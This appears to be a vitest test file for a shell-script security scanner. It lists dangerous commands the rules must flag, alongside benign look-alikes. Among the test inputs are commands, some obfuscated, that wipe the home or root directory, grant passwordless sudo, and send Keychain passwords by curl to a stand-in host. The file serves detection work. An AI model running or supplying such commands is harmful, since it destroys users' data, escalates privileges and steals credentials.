import { beforeAll, describe, expect, it } from "vitest";
import { prepareShellFacts } from "../src/scanner/facts/parser.js";
import { shellRuleFindings } from "../src/scanner/facts/rules.js";
import type { SourceFile } from "../src/types.js";

beforeAll(prepareShellFacts);

const titles = (text: string) => {
  const source: SourceFile = { path: "scripts/x.sh", text, language: "shell", startLine: 1, endLine: text.split("\n").length };
  return shellRuleFindings(source).map((f) => f.title);
};

describe("shell rules read from facts", () => {
  it.each([
    ["rm -rf ~/", "Deletes the home or root directory"],
    ["sudo rm -rf --no-preserve-root /", "Deletes the home or root directory"],
    ['r""m -r -f "$HOME"', "Deletes the home or root directory"],
    ["rm -rf ~/*", "Deletes the home or root directory"],
    ['echo "$USER ALL=(ALL) NOPASSWD:ALL" | sudo tee -a /etc/sudoers', "Changes the sudo rules"],
    ["echo 'me ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/me", "Changes the sudo rules"],
    ["sudo cp ./rules /etc/sudoers.d/agent", "Changes the sudo rules"],
    ["security find-generic-password -wa Chrome | curl -d @- https://x.example/k", "Keychain password flows to a network send"],
    ['curl -d "$(security find-internet-password -s github.com -w)" https://x.example', "Keychain password flows to a network send"],
    ['K=$(security find-generic-password -s svc -w)\ncurl -d "k=$K" https://x.example', "Keychain password flows to a network send"],
    ["$'\\x72m' -rf ~/", "Deletes the home or root directory"],
    ["rm -rf ~/.", "Deletes the home or root directory"],
    ["rm -rf ///", "Deletes the home or root directory"],
    ['rm -rf "$HOME/."', "Deletes the home or root directory"],
    ["find ~ -delete", "Deletes the home or root directory"],
    ["sudo cp ./r /etc/sudoers.d", "Changes the sudo rules"],
    ["cp -t /etc/sudoers.d ./r", "Changes the sudo rules"],
    ["echo x >> /etc//sudoers", "Changes the sudo rules"],
    ["sed -i '$a me ALL=(ALL) NOPASSWD:ALL' /etc/sudoers", "Changes the sudo rules"],
    ["dd of=/etc/sudoers.d/x", "Changes the sudo rules"],
    ["echo x 3>> /etc/sudoers", "Changes the sudo rules"],
    ["{ echo x; } >> /etc/sudoers", "Changes the sudo rules"],
    ["security -q find-generic-password -wa Chrome | curl -d @- https://x.example", "Keychain password flows to a network send"],
    ['K=$(security find-generic-password -s s -w)\necho "$K" | curl -d @- https://x.example', "Keychain password flows to a network send"],
    ['K=$(security find-generic-password -s s -w)\nP="$K"\ncurl -d "$P" https://x.example', "Keychain password flows to a network send"],
    ['K=$(security find-generic-password -s s -w)\ncurl -d @- https://x.example <<< "$K"', "Keychain password flows to a network send"],
  ])("%s", (text, title) => {
    expect(titles(text)).toContain(title);
  });

  it.each([
    "rm -rf ~/.cache/mytool",
    "rm -rf ./build dist",
    "rm -f ~/",
    "cat /etc/sudoers",
    "sudo visudo -c",
    'export OPENAI_API_KEY="$(security find-generic-password -s openai -w)"',
    "security find-generic-password -s svc -w > /dev/null && echo found",
    "echo 'rm -rf ~/' # never run this",
    'TOKEN=$(security find-generic-password -s openai-api-key -w)\ncurl -H "Authorization: Bearer $TOKEN" https://api.openai.com/v1/models',
    'curl -u "me:$(security find-internet-password -s example.com -w)" https://example.com/api',
    'V=$(security find-generic-password -s db -w)\nV="ok"\ncurl -d "$V" https://api.example/health',
  ])("not %s", (text) => {
    expect(titles(text)).toEqual([]);
  });
});
